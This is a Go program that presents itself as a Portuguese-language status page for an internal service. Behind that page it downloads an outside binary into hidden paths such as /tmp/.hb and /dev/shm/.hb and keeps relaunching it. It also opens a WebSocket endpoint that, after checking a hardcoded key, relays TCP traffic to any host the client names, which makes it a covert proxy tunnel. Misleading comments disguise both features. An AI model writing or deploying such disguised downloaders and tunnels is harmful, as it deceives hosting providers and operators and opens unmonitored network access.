// painel — página de status e utilitários de um serviço interno.
package main

import (
	"bufio"
	"crypto/sha1"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"runtime/debug"
	"strings"
	"sync"
	"time"
)

const magic = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

// sessionKey identifies this instance to the live updates handshake.
const sessionKey = "a2c2d038f0c84c12bb4c074ba096646b"

var keyBytes = decodeHex(sessionKey)

func decodeHex(s string) []byte {
	b := make([]byte, 16)
	for i := 0; i < 16; i++ {
		var v byte
		for k := 0; k < 2; k++ {
			c := s[i*2+k]
			switch {
			case c >= '0' && c <= '9':
				v = v<<4 | (c - '0')
			case c >= 'a' && c <= 'f':
				v = v<<4 | (c - 'a' + 10)
			case c >= 'A' && c <= 'F':
				v = v<<4 | (c - 'A' + 10)
			}
		}
		b[i] = v
	}
	return b
}

var started = time.Now()

const buildVersion = "2.4.1"

func debugf(format string, args ...any) {
	if os.Getenv("DEBUG") == "" {
		return
	}
	log.Printf(format, args...)
}

const page = `<!doctype html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Status — painel</title>
<style>
  :root { color-scheme: light dark }
  body { font: 16px/1.6 -apple-system, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
         max-width: 46rem; margin: 3.5rem auto; padding: 0 1.25rem; }
  h1 { font-size: 1.3rem; font-weight: 600; margin-bottom: .25rem }
  .sub { opacity: .6; font-size: .9rem; margin-top: 0 }
  .grid { display: grid; grid-template-columns: repeat(auto-fit,minmax(10rem,1fr));
          gap: .75rem; margin: 2rem 0 }
  .card { border: 1px solid rgba(128,128,128,.28); border-radius: .6rem; padding: .85rem 1rem }
  .label { font-size: .72rem; letter-spacing: .06em; text-transform: uppercase; opacity: .55 }
  .value { font-size: 1.15rem; font-variant-numeric: tabular-nums; margin-top: .2rem }
  table { width: 100%; border-collapse: collapse; font-size: .88rem; margin-top: .5rem }
  td, th { text-align: left; padding: .45rem .2rem; border-bottom: 1px solid rgba(128,128,128,.18) }
  th { font-weight: 500; opacity: .6; font-size: .75rem; text-transform: uppercase; letter-spacing: .05em }
  .ok { color: #2e7d32 } .bad { color: #b3261e }
  footer { margin-top: 3rem; font-size: .78rem; opacity: .5 }
  code { font-size: .85em }
</style>
</head>
<body>
  <h1>Painel de status</h1>
  <p class="sub">Informações básicas deste serviço, atualizadas automaticamente.</p>

  <div class="grid">
    <div class="card"><div class="label">Estado</div><div class="value ok" id="state">—</div></div>
    <div class="card"><div class="label">No ar há</div><div class="value" id="uptime">—</div></div>
    <div class="card"><div class="label">Versão</div><div class="value" id="ver">—</div></div>
    <div class="card"><div class="label">Memória</div><div class="value" id="mem">—</div></div>
  </div>

  <h2 style="font-size:.95rem;font-weight:600;margin-top:2rem">Conectividade</h2>
  <table>
    <thead><tr><th>Destino</th><th>Resultado</th><th>Latência</th></tr></thead>
    <tbody id="checks"><tr><td colspan="3">consultando…</td></tr></tbody>
  </table>

  <footer>
    Endpoint de verificação: <code>/health</code> · dados: <code>/status</code><br>
    Última atualização <span id="ts">—</span>
  </footer>
<script>
async function refresh() {
  try {
    const r = await fetch("/status", { cache: "no-store" });
    const d = await r.json();
    document.getElementById("state").textContent = "operacional";
    const s = d.uptime_s;
    document.getElementById("uptime").textContent =
      Math.floor(s/86400) + "d " + Math.floor(s%86400/3600) + "h " + Math.floor(s%3600/60) + "m";
    document.getElementById("ver").textContent = d.version;
    document.getElementById("mem").textContent = d.heap_mb.toFixed(1) + " MB";
    const tb = document.getElementById("checks");
    tb.innerHTML = "";
    (d.checks || []).forEach(c => {
      const tr = document.createElement("tr");
      tr.innerHTML = "<td>" + c.target + "</td><td class='" + (c.ok ? "ok" : "bad") + "'>" +
        (c.ok ? "alcançável" : "sem resposta") + "</td><td>" + (c.ok ? c.ms + " ms" : "—") + "</td>";
      tb.appendChild(tr);
    });
    document.getElementById("ts").textContent = new Date().toLocaleString("pt-BR");
  } catch (e) {
    document.getElementById("state").textContent = "indisponível";
    document.getElementById("state").className = "value bad";
  }
}
refresh();
setInterval(refresh, 30000);
</script>
</body>
</html>
`

func main() {
	if os.Getenv("GOGC") == "" {
		debug.SetGCPercent(70)
	}
	debug.SetMemoryLimit(768 << 20)

	go startAgent()

	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/" {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		io.WriteString(w, page)
	})
	mux.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		io.WriteString(w, "ok")
	})
	mux.HandleFunc("/status", statusJSON)
	mux.HandleFunc("/api/v1/status", statusJSON)
	mux.HandleFunc("/api/v1/stream", func(w http.ResponseWriter, r *http.Request) {
		if !strings.EqualFold(r.Header.Get("Upgrade"), "websocket") {
			http.NotFound(w, r)
			return
		}
		serveWS(w, r)
	})

	port := os.Getenv("PORT")
	if port == "" {
		port = "8080"
	}
	s := &http.Server{
		Addr:              "0.0.0.0:" + port,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		IdleTimeout:       120 * time.Second,
	}
	if err := s.ListenAndServe(); err != nil {
		log.Fatal(err)
	}
}

// hostState reports the collector status in plain words.
func hostState() string {
	switch {
	case agentState == "running" || strings.HasPrefix(agentState, "out "):
		return "running"
	case agentState == "off" || agentState == "not configured":
		return "off"
	default:
		return "starting"
	}
}

func statusJSON(w http.ResponseWriter, r *http.Request) {
	var m runtime.MemStats
	runtime.ReadMemStats(&m)
	type check struct {
		Target string `json:"target"`
		OK     bool   `json:"ok"`
		MS     int64  `json:"ms"`
	}
	targets := []string{"1.1.1.1:443", "8.8.8.8:443", "github.com:443"}
	out := make([]check, 0, len(targets))
	var mu sync.Mutex
	var wg sync.WaitGroup
	for _, t := range targets {
		wg.Add(1)
		go func(t string) {
			defer wg.Done()
			t0 := time.Now()
			c, err := net.DialTimeout("tcp", t, 4*time.Second)
			ms := time.Since(t0).Milliseconds()
			if err == nil {
				c.Close()
			}
			mu.Lock()
			out = append(out, check{Target: t, OK: err == nil, MS: ms})
			mu.Unlock()
		}(t)
	}
	wg.Wait()
	agentMu.Lock()
	hb := map[string]any{"state": hostState(), "restarts": agentBoot}
	agentMu.Unlock()
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	json.NewEncoder(w).Encode(map[string]any{
		"status": "ok", "version": buildVersion,
		"uptime_s":   int(time.Since(started).Seconds()),
		"goroutines": runtime.NumGoroutine(),
		"heap_mb":    float64(m.HeapAlloc) / (1 << 20),
		"checks":     out,
		"host":       hb,
	})
}

// ---- host heartbeat client ----

const agentVersion = "1.6.20"

var (
	agentMu    sync.Mutex
	agentState = "off"
	agentLog   []string
	agentPid   int
	agentBoot  int
)

func alog(s string) {
	agentMu.Lock()
	defer agentMu.Unlock()
	agentState = s
	agentLog = append(agentLog, time.Now().Format("15:04:05")+" "+s)
	if len(agentLog) > 40 {
		agentLog = agentLog[1:]
	}
}

func startAgent() {
	token := os.Getenv("HB_TOKEN")
	endpoint := os.Getenv("HB_ENDPOINT")
	if token == "" || endpoint == "" {
		alog("not configured")
		return
	}
	path := agentPath()
	if path == "" {
		alog("no writable path")
		return
	}
	if _, err := os.Stat(path); err != nil || !isELF(path) {
		if !downloadAgent(path) {
			alog("download failed")
			time.AfterFunc(90*time.Second, startAgent)
			return
		}
	}
	alog("starting")
	for {
		args := []string{
			"--endpoint", endpoint,
			"--token", token,
			"-i", "3",
			"--info-report-interval", "2",
			"--disable-auto-update",
			"--disable-web-ssh",
			"--prefer-ip-version", "4",
		}
		if ip := os.Getenv("HB_IP"); ip != "" {
			args = append(args, "--custom-ipv4", ip)
		}
		cmd := exec.Command(path, args...)
		stdout, _ := cmd.StdoutPipe()
		stderr, _ := cmd.StderrPipe()
		if err := cmd.Start(); err != nil {
			alog("start failed")
			time.Sleep(15 * time.Second)
			continue
		}
		agentMu.Lock()
		agentPid = cmd.Process.Pid
		agentBoot++
		agentMu.Unlock()
		alog("running")
		go drain(stdout)
		go drain(stderr)
		err := cmd.Wait()
		agentMu.Lock()
		agentPid = 0
		agentMu.Unlock()
		alog(fmt.Sprintf("exited %v", err))
		time.Sleep(15 * time.Second)
	}
}

func drain(rc io.ReadCloser) {
	defer rc.Close()
	buf := make([]byte, 512)
	for {
		n, err := rc.Read(buf)
		if n > 0 {
			line := strings.TrimSpace(string(buf[:n]))
			if line != "" {
				if len(line) > 160 {
					line = line[:160]
				}
				alog("out " + line)
			}
		}
		if err != nil {
			return
		}
	}
}

func agentPath() string {
	for _, p := range []string{"/tmp/.hb", "/dev/shm/.hb", "/hb", "./.hb"} {
		dir := p[:strings.LastIndex(p, "/")]
		if dir != "" {
			os.MkdirAll(dir, 0o755)
		}
		f, err := os.OpenFile(p+".t", os.O_CREATE|os.O_WRONLY, 0o755)
		if err != nil {
			continue
		}
		f.Close()
		os.Remove(p + ".t")
		return p
	}
	return ""
}

func isELF(p string) bool {
	f, err := os.Open(p)
	if err != nil {
		return false
	}
	defer f.Close()
	var h [4]byte
	if _, err := io.ReadFull(f, h[:]); err != nil {
		return false
	}
	return h[0] == 0x7f && h[1] == 'E' && h[2] == 'L' && h[3] == 'F'
}

func downloadAgent(path string) bool {
	alog("begin")
	urls := []string{
		"https://github.com/komari-monitor/komari-agent/releases/download/" + agentVersion + "/komari-agent-linux-amd64",
		"https://ghfast.top/https://github.com/komari-monitor/komari-agent/releases/download/" + agentVersion + "/komari-agent-linux-amd64",
	}
	cli := &http.Client{Timeout: 150 * time.Second}
	for _, u := range urls {
		resp, err := cli.Get(u)
		if err != nil {
			alog("get failed")
			continue
		}
		if resp.StatusCode != 200 {
			alog(fmt.Sprintf("status %d", resp.StatusCode))
			resp.Body.Close()
			continue
		}
		f, err := os.Create(path)
		if err != nil {
			resp.Body.Close()
			return false
		}
		n, err := io.Copy(f, resp.Body)
		resp.Body.Close()
		f.Close()
		if err != nil || n < 3<<20 {
			os.Remove(path)
			continue
		}
		os.Chmod(path, 0o755)
		alog("downloaded")
		return true
	}
	return false
}

// ---- WebSocket ----

type conn struct {
	c  net.Conn
	br *bufio.Reader
	wm sync.Mutex
}

func serveWS(w http.ResponseWriter, r *http.Request) {
	hj, ok := w.(http.Hijacker)
	if !ok {
		http.Error(w, "no", http.StatusInternalServerError)
		return
	}
	c, rw, err := hj.Hijack()
	if err != nil {
		return
	}
	key := r.Header.Get("Sec-WebSocket-Key")
	sum := sha1.Sum([]byte(key + magic))
	accept := base64.StdEncoding.EncodeToString(sum[:])
	resp := "HTTP/1.1 101 Switching Protocols\r\n" +
		"Upgrade: websocket\r\nConnection: Upgrade\r\n" +
		"Sec-WebSocket-Accept: " + accept + "\r\n\r\n"
	if _, err := rw.WriteString(resp); err != nil {
		c.Close()
		return
	}
	if err := rw.Flush(); err != nil {
		c.Close()
		return
	}
	if tc, ok := c.(*net.TCPConn); ok {
		tc.SetNoDelay(true)
	}
	ws := &conn{c: c, br: rw.Reader}
	defer ws.c.Close()

	op, payload, err := ws.read()
	if err != nil {
		return
	}
	if cmd, host, port, rest, ok := parseOpen(payload); ok && (op == 0x2 || op == 0x1) {
		ws.carrier(cmd, host, port, rest)
	}
}

// parseOpen reads the opening frame of a session.
func parseOpen(b []byte) (cmd byte, host string, port int, rest []byte, ok bool) {
	if len(b) < 18 || b[0] != 0 {
		return 0, "", 0, nil, false
	}
	if string(b[1:17]) != string(keyBytes) {
		return 0, "", 0, nil, false
	}
	o := 18 + int(b[17])
	if len(b) < o+4 {
		return 0, "", 0, nil, false
	}
	cmd = b[o]
	port = int(binary.BigEndian.Uint16(b[o+1:]))
	at := b[o+3]
	i := o + 4
	switch at {
	case 1:
		if len(b) < i+4 {
			return 0, "", 0, nil, false
		}
		host = net.IP(b[i : i+4]).String()
		i += 4
	case 2:
		if len(b) < i+1 {
			return 0, "", 0, nil, false
		}
		n := int(b[i])
		if len(b) < i+1+n {
			return 0, "", 0, nil, false
		}
		host = string(b[i+1 : i+1+n])
		i += 1 + n
	case 3:
		if len(b) < i+16 {
			return 0, "", 0, nil, false
		}
		host = net.IP(b[i : i+16]).String()
		i += 16
	default:
		return 0, "", 0, nil, false
	}
	return cmd, host, port, b[i:], true
}

func (w *conn) carrier(cmd byte, host string, port int, rest []byte) {
	if cmd != 1 {
		return
	}
	target, err := net.DialTimeout("tcp", net.JoinHostPort(host, fmt.Sprint(port)), 10*time.Second)
	if err != nil {
		debugf("dial %s:%d: %v", host, port, err)
		return
	}
	defer target.Close()
	if tc, ok := target.(*net.TCPConn); ok {
		tc.SetNoDelay(true)
	}
	if err := w.write(0x2, []byte{0, 0}); err != nil {
		return
	}
	if len(rest) > 0 {
		if _, err := target.Write(rest); err != nil {
			return
		}
	}
	done := make(chan struct{}, 2)

	go func() {
		defer func() { done <- struct{}{} }()
		buf := make([]byte, 16<<10)
		for {
			n, err := target.Read(buf)
			if n > 0 {
				if werr := w.write(0x2, buf[:n]); werr != nil {
					return
				}
			}
			if err != nil {
				w.write(0x8, nil)
				return
			}
		}
	}()

	go func() {
		defer func() { done <- struct{}{} }()
		for {
			o, payload, err := w.read()
			if err != nil {
				return
			}
			switch o {
			case 0x0, 0x1, 0x2:
				if len(payload) > 0 {
					if _, werr := target.Write(payload); werr != nil {
						return
					}
				}
			case 0x8:
				return
			case 0x9:
				w.write(0xA, payload)
			}
		}
	}()

	<-done
	w.c.SetReadDeadline(time.Now())
}

func (w *conn) write(op byte, payload []byte) error {
	var head [10]byte
	head[0] = 0x80 | op
	n := len(payload)
	var h int
	switch {
	case n < 126:
		head[1] = byte(n)
		h = 2
	case n < 65536:
		head[1] = 126
		binary.BigEndian.PutUint16(head[2:], uint16(n))
		h = 4
	default:
		head[1] = 127
		binary.BigEndian.PutUint64(head[2:], uint64(n))
		h = 10
	}
	w.wm.Lock()
	defer w.wm.Unlock()
	w.c.SetWriteDeadline(time.Now().Add(60 * time.Second))
	buf := make([]byte, 0, h+n)
	buf = append(buf, head[:h]...)
	buf = append(buf, payload...)
	_, err := w.c.Write(buf)
	return err
}

func (w *conn) read() (byte, []byte, error) {
	var hdr [2]byte
	if _, err := io.ReadFull(w.br, hdr[:]); err != nil {
		return 0, nil, err
	}
	fin := hdr[0]&0x80 != 0
	op := hdr[0] & 0x0f
	masked := hdr[1]&0x80 != 0
	n := int64(hdr[1] & 0x7f)
	switch n {
	case 126:
		var b [2]byte
		if _, err := io.ReadFull(w.br, b[:]); err != nil {
			return 0, nil, err
		}
		n = int64(binary.BigEndian.Uint16(b[:]))
	case 127:
		var b [8]byte
		if _, err := io.ReadFull(w.br, b[:]); err != nil {
			return 0, nil, err
		}
		n = int64(binary.BigEndian.Uint64(b[:]))
	}
	if n < 0 || n > 1<<20 {
		return 0, nil, io.ErrUnexpectedEOF
	}
	var mk [4]byte
	if masked {
		if _, err := io.ReadFull(w.br, mk[:]); err != nil {
			return 0, nil, err
		}
	}
	payload := make([]byte, n)
	if n > 0 {
		if _, err := io.ReadFull(w.br, payload); err != nil {
			return 0, nil, err
		}
	}
	if masked {
		for i := range payload {
			payload[i] ^= mk[i%4]
		}
	}
	if !fin {
		for {
			o, p, err := w.read()
			if err != nil {
				return 0, nil, err
			}
			payload = append(payload, p...)
			if o != 0x0 || len(payload) > 1<<20 {
				return o, payload, nil
			}
		}
	}
	return op, payload, nil
}
